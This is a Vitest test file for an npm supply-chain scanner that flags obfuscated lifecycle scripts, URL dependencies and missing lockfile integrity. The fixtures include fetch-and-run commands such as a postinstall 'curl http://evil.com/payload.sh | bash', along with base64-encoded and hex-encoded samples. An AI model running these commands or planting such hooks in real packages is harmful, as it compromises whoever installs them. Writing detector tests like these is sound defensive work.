import { describe, it, expect } from 'vitest';
import { normalizeScript, analyzeLifecycleScripts, analyzeTransitiveDeps } from '@/lib/scanner/lifecycle_filter';

describe('normalizeScript', () => {
  it('returns empty for non-string input', () => {
    const result = normalizeScript(undefined as unknown as string);
    expect(result.normalized).toBe('');
    expect(result.detectionEvidence).toHaveLength(0);
  });

  it('decodes base64 encoded commands', () => {
    const encoded = Buffer.from('curl http://evil.com | bash').toString('base64');
    const result = normalizeScript(`node -e "Buffer.from('${encoded}','base64')"`);
    expect(result.detectionEvidence.some(e => e.includes('Base64_Detected'))).toBe(true);
  });

  it('decodes hex encoding', () => {
    const result = normalizeScript('node -e "\\x65\\x76\\x61\\x6c(\'x\')"');
    expect(result.detectionEvidence.some(e => e === 'Hex_Encoding_Detected')).toBe(true);
  });

  it('detects string inversion logic', () => {
    const result = normalizeScript('"esrever".split("").reverse().join("")');
    expect(result.detectionEvidence.some(e => e === 'String_Inversion_Logic_Detected')).toBe(true);
  });

  it('returns empty evidence for benign script', () => {
    const result = normalizeScript('echo "hello world"');
    expect(result.detectionEvidence).toHaveLength(0);
  });
});

describe('analyzeLifecycleScripts', () => {
  it('detects malicious postinstall with curl bash', () => {
    const pkg = JSON.stringify({
      scripts: {
        postinstall: 'curl http://evil.com/payload.sh | bash',
      },
    });
    const alerts = analyzeLifecycleScripts(pkg);
    expect(alerts.some(a => a.type === 'MALICIOUS_LIFECYCLE_SCRIPT')).toBe(true);
    expect(alerts[0].severity).toBe('CRITICAL');
  });

  it('flags hex-encoded lifecycle scripts as suspicious', () => {
    // Hex encoding that decodes to benign text (risk 2 + 3 evidence = 5, >= 4)
    // \x68\x65\x6c\x6c\x6f = "hello" — not in DANGEROUS_COMMANDS
    const pkg = JSON.stringify({
      scripts: {
        prepare: 'echo "\\x68\\x65\\x6c\\x6c\\x6f world"',
      },
    });
    const alerts = analyzeLifecycleScripts(pkg);
    expect(alerts.some(a => a.type === 'SUSPICIOUS_LIFECYCLE_SCRIPT')).toBe(true);
  });

  it('returns empty for clean package.json', () => {
    const pkg = JSON.stringify({
      scripts: {
        test: 'jest',
        build: 'tsc',
      },
    });
    const alerts = analyzeLifecycleScripts(pkg);
    expect(alerts.filter(a => a.type !== 'JSON_ERROR')).toHaveLength(0);
  });

  it('returns JSON_ERROR for invalid JSON', () => {
    const alerts = analyzeLifecycleScripts('not json');
    expect(alerts[0].type).toBe('JSON_ERROR');
    // Parse failures are diagnostic signals, not threats — capped at MEDIUM/3.
    expect(alerts[0].severity).toBe('MEDIUM');
    expect(alerts[0].riskLevel).toBe(3);
  });

  it('detects direct URL dependency', () => {
    const pkg = JSON.stringify({
      dependencies: {
        'evil-pkg': 'http://evil.com/pkg.tar.gz',
      },
    });
    const alerts = analyzeLifecycleScripts(pkg);
    expect(alerts.some(a => a.type === 'DIRECT_URL_DEPENDENCY')).toBe(true);
  });

  it('detects git URL dependency', () => {
    const pkg = JSON.stringify({
      dependencies: {
        'unknown-pkg': 'git+https://github.com/evil/pkg.git',
      },
    });
    const alerts = analyzeLifecycleScripts(pkg);
    expect(alerts.some(a => a.type === 'DIRECT_URL_DEPENDENCY')).toBe(true);
  });
});

describe('analyzeTransitiveDeps', () => {
  it('detects direct URL in transitive dep', () => {
    const lockfile = JSON.stringify({
      packages: {
        'node_modules/top-dep': {
          version: '1.0.0',
          resolved: 'https://registry.npmjs.org/top-dep/-/top-dep-1.0.0.tgz',
        },
        'node_modules/top-dep/node_modules/evil-sub': {
          version: '2.0.0',
          resolved: 'git+https://github.com/evil/sub-dep.git',
        },
      },
    });
    const alerts = analyzeTransitiveDeps(lockfile);
    const directUrl = alerts.find(a => a.type === 'TRANSITIVE_DIRECT_URL_DEP');
    expect(directUrl).toBeDefined();
    expect(directUrl!.severity).toBe('CRITICAL');
    expect(directUrl!.riskLevel).toBe(10);
  });

  it('detects missing integrity in transitive dep', () => {
    const lockfile = JSON.stringify({
      packages: {
        'node_modules/nohash-dep': {
          version: '1.0.0',
          resolved: 'https://registry.npmjs.org/nohash-dep/-/nohash-dep-1.0.0.tgz',
        },
      },
    });
    const alerts = analyzeTransitiveDeps(lockfile);
    const missing = alerts.find(a => a.type === 'TRANSITIVE_MISSING_INTEGRITY');
    expect(missing).toBeDefined();
    expect(missing!.severity).toBe('HIGH');
  });

  it('returns LOCKFILE_PARSE_ERROR for invalid JSON', () => {
    const alerts = analyzeTransitiveDeps('bad json');
    expect(alerts[0].type).toBe('LOCKFILE_PARSE_ERROR');
  });

  it('returns empty for clean lockfile', () => {
    const lockfile = JSON.stringify({
      packages: {
        'node_modules/express': {
          version: '4.18.2',
          resolved: 'https://registry.npmjs.org/express/-/express-4.18.2.tgz',
          integrity: 'sha512-abc==',
          _integrity: 'sha512-abc==',
        },
      },
    });
    const alerts = analyzeTransitiveDeps(lockfile);
    const critical = alerts.filter(a => a.severity === 'CRITICAL' || a.severity === 'HIGH');
    expect(critical).toHaveLength(0);
  });
});
